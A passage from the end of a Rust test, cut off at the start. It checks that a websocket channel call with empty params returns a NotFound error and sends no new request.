                    params_json: "{}".into(),
                },
            )
            .await
            .unwrap_err();
        assert!(matches!(err, WsError::NotFound(_)), "{err}");
        assert_eq!(channel.state.lock().unwrap().requests.len(), before);
    }
}
